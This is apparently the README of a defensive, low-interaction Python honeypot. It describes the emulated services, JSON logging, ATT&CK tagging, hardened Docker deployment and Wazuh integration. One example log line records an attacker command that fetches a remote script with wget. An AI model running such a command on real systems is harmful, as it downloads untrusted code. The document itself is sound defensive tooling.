# PyHoneypot

A lightweight, **low-interaction honeypot** written in pure Python (stdlib only, no dependencies).
It emulates common attacker targets, records what they do, and produces structured JSON logs
that plug straight into a SIEM.

> Defensive security project: nothing attacker-supplied is ever executed, and the "shell" only
> returns canned text.

## Features

| Service | Port (default) | What it captures |
|---|---|---|
| SSH (banner-only decoy) | 2222 | Client version string (identifies scanners/tools such as libssh, Go, PuTTY) |
| Telnet (fake login + shell) | 2323 | Usernames, passwords, every command typed, download attempts |
| HTTP (fake router/admin login) | 8080 | Requests, User-Agents, submitted credentials, scanner paths |

- **Structured JSONL logging** with session IDs, timestamps (UTC), source/destination ports
- **MITRE ATT&CK tagging** of behaviour (e.g. `ingress-tool-transfer` T1105, `credential-file-access` T1003)
- **Built-in report** command: top IPs, credentials, commands, paths, ATT&CK tags
- **Hardening**: per-IP and global connection caps, idle and session timeouts, input size limits, log rotation
- Async (`asyncio`): handles many simultaneous connections in a single process

## Quick start

```bash
git clone https://github.com/<you>/pyhoneypot && cd pyhoneypot
python3 honeypot.py run                 # binds 127.0.0.1 for local testing
python3 test_honeypot.py                # smoke test
python3 honeypot.py report              # summarise logs/honeypot.jsonl
```

Try it from another terminal:

```bash
telnet 127.0.0.1 2323
curl -i http://127.0.0.1:8080/
curl -d 'username=admin&password=admin' http://127.0.0.1:8080/login
```

### Example log line

```json
{"timestamp":"2026-11-30T09:12:41.220+00:00","event":"command","service":"telnet",
 "session":"a1b2c3d4e5f6","src_ip":"203.0.113.7","src_port":51544,"dst_port":2323,
 "command":"wget http://198.51.100.9/x.sh",
 "tags":[{"tag":"ingress-tool-transfer","attack_id":"T1105"}]}
```

## Deploying safely

Only expose this on an **isolated VM or container** with no access to anything you care about,
and never on a machine that holds real credentials.

```bash
docker build -t pyhoneypot .
docker run -d --name honeypot --read-only --cap-drop ALL \
  -p 22:2222 -p 23:2323 -p 80:8080 -v $PWD/logs:/app/logs pyhoneypot
```

Move your real SSH daemon off port 22 first. Check your provider's and local rules on running
honeypots before exposing one to the internet.

## SIEM integration

Logs are one JSON object per line, so they can be ingested directly. For Wazuh, add to the agent's
`ossec.conf`:

```xml
<localfile>
  <log_format>json</log_format>
  <location>/path/to/pyhoneypot/logs/honeypot.jsonl</location>
</localfile>
```

Then write custom rules keyed on `event`, `tags.tag`, or repeated `auth_attempt` events from one `src_ip`.

## Design notes and limitations

- **Low interaction by design.** No real services are exposed, which keeps risk low but means
  skilled attackers can fingerprint it (e.g. the SSH decoy does no key exchange).
- Credentials are logged in plaintext because they are attacker-supplied. Treat log files as sensitive
  and don't share them unredacted.
- Possible extensions: full SSH via `paramiko`, GeoIP/ASN enrichment, IP reputation lookups
  (AbuseIPDB), a Grafana/Kibana dashboard, SMB/FTP/MySQL decoys.

## License

GNU General Public License v3.0
